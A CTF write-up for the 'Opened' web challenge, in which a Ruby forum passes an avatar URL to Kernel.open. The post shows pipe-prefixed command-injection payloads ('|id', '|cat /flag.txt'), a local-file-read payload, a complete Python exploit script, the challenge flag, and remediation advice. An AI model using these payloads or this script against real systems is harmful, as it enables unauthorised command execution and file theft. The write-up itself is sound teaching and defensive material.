---
title: "Hack The Holidays CTF 2026: Opened (Web, Ruby open() RCE)"
description: "An avatar import by URL turned into command execution."
date: 2026-12-28 20:50:00 +0000
categories: [Writeups, Hack The Holidays CTF 2026]
hidden: true
tags: [ctf, hacktheholidays, web, rce, ssrf, lfi, ruby]
---

## Challenge Summary

| Attribute | Details |
|:---|:---|
| **Event** | [Hack The Holidays CTF 2026](https://peshawarpentesters.org/) |
| **Category** | Web / Command injection via Ruby Kernel.open |
| **Difficulty** | Medium |
| **Platform** | WebVerse Labs |
| **Flag** | `WEBVERSE{edd9ccd5a0378aad26043abbbc846115}` |
| **Solved By** | **0xR3v3ng3r** |

---

### The infamous Ruby Kernel.open on user input

**Overview.** Opened is a forum (a coffee-themed "Portafilter" board) written in Ruby. It offers a feature that immediately sounds risky: import your avatar from a URL. "The server fetches a URL I provide" is the ideal candidate for SSRF, and depending on the implementation, for LFI (file read) or even RCE (command execution).

**Reconnaissance.** After sign-up and login, the settings page offers an "avatar URL" field submitted via:

```
POST /settings/avatar     (field: avatar_url)
```

The app fetches the pointed resource and reflects a result (the content or a message) on the profile/settings page. That reflection is key: if we divert the mechanism to read a file or run a command, the result will be visible directly in the response (in-band exploitation).

**The vulnerability: Ruby's `Kernel.open`.** In Ruby, the `open(...)` method (`Kernel#open`) is infamous. When given a user-controlled string it has two dangerous behaviours: if the string does not start with `http://` / `https://`, it is treated as a local file path, leading to LFI; and if the string starts with the pipe character `|`, Ruby treats the rest as a shell command to execute, leading to RCE.

![The Kernel.open sink](/assets/img/posts/hack-the-holidays-2026/opened/fig1_sink.png){: .shadow .rounded-10 }

Here, `avatar_url` lands in an `open(avatar_url)`. The importer is meant to handle only HTTP URLs, but nothing validates the scheme. So we have both primitives.

**Exploitation.** First we prove command execution: submitting `avatar_url = |id` makes Ruby run `id` through the shell and the result is reflected:

```
avatar_url = |id
-> uid=... gid=... groups=...
```

Arbitrary command execution confirmed. Then we read the flag, two paths work: RCE with `avatar_url = |cat /flag.txt`, or LFI with `avatar_url = /flag.txt` (direct file read, no shell). Both return the file content on the page.

![RCE / LFI and flag](/assets/img/posts/hack-the-holidays-2026/opened/fig2_flag.png){: .shadow .rounded-10 }

**Flag:** `WEBVERSE{edd9ccd5a0378aad26043abbbc846115}`

### Final exploit (A to Z)

`exploit.py`: sign up/login, `POST /settings/avatar` with `|id` (RCE proof), then `|cat /flag.txt` / `/flag.txt`, extract the reflected flag.

```bash
python exploit.py https://<instance>.mystery-challenges.webverselabs-pro.com
```

{% raw %}
```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Exploit A-Z - Challenge "Opened" (Hack The Holiday's 2026, MEDIUM, ~ pts)
-------------------------------------------------------------------------
Forum "Portafilter". L'import d'avatar par URL (POST /settings/avatar, champ
avatar_url) finit dans le Kernel.open() de Ruby. Or Kernel.open traite une
valeur qui ne commence PAS par http:// comme un CHEMIN LOCAL, et une valeur
commencant par '|' comme une COMMANDE SHELL a executer. On a donc :
  - LFI  : avatar_url = "/flag.txt"   -> lit le fichier, reflete dans la page
  - RCE  : avatar_url = "|cat /flag.txt" (ou "|id") -> execute la commande

Usage : python exploit.py https://<instance>...  [login] [password]
"""
import sys, re, requests

BASE = sys.argv[1].rstrip("/") if len(sys.argv) > 1 else "http://localhost"
S = requests.Session()

def login_or_register():
    import random, string
    u = "u" + "".join(random.choices(string.ascii_lowercase+string.digits, k=7))
    S.post(BASE + "/register",
           data={"username": u, "email": u+"@ex.com", "password": "Passw0rd!123"},
           allow_redirects=True, timeout=20)
    S.post(BASE + "/login",
           data={"username": u, "password": "Passw0rd!123"},
           allow_redirects=True, timeout=20)
    return u

def set_avatar(value):
    S.post(BASE + "/settings/avatar", data={"avatar_url": value},
           allow_redirects=True, timeout=25)
    # la sortie de Kernel.open est refletee dans la page de profil / settings
    return S.get(BASE + "/settings", timeout=20).text

def main():
    print("[*] compte :", login_or_register())

    # 1) Preuve RCE : '|id' -> Kernel.open('|id') execute la commande
    out = set_avatar("|id")
    m = re.search(r"uid=\d+\([^)]+\)[^<\n]*", out)
    print("[*] RCE (|id) :", m.group(0) if m else "(voir /settings)")

    # 2) Lecture du flag
    for value in ["|cat /flag.txt", "/flag.txt"]:
        out = set_avatar(value)
        f = re.search(r"WEBVERSE\{[^}]+\}", out)
        print(f"[*] avatar_url={value!r:<18} -> {'FLAG!' if f else 'pas de flag'}")
        if f:
            print("\n[+] FLAG :", f.group(0)); return
    print("[-] flag non trouve (ajuster le chemin)")

if __name__ == "__main__":
    main()
```
{% endraw %}

### Analysis

**The attack path, end to end.** The forum lets you import an avatar from a URL. The `avatar_url` field is passed as-is to Ruby's `open` (`Kernel#open`), which interprets a value starting with `|` as a shell command and a value with no HTTP scheme as a local path. We submit `|id` to prove command execution, then `|cat /flag.txt` (or simply `/flag.txt` as LFI); because the return of `open` is reflected on the profile page, the flag content appears directly in the response.

**The logic behind the challenge.** The core issue is using `Kernel#open` on user input, a well-known command injection / SSRF / LFI (CWE-78 / CWE-918 / CWE-73) in Ruby. The trap is that `open` looks harmless ("open a URL") but its polymorphic behaviour (URL, file, or command via `|`) makes it extremely dangerous as soon as its argument is not strictly controlled. The developer likely wanted a simple "download the image at this URL" without realizing they were opening the door to command execution. The reflected output turns the flaw into trivial in-band exploitation.

**How to fix it.** Never pass user input to `Kernel#open`. To download a remote resource, use an explicit HTTP client (`Net::HTTP`, `Faraday`, or `open-uri` with restrictions) that accepts only `http`/`https` schemes, after strict URL validation (scheme, host). Also guard against SSRF: forbid private/loopback addresses and cloud metadata, resolve then verify the target IP. For hardening, the app should run under a least-privilege account, the flag should not be readable by the web process, and an import return should never reflect the raw fetched content. In short: validate scheme and host, avoid the "magic" `open`, and treat every remote import as a sensitive operation.

---

*Challenge solved by **0xR3v3ng3r***
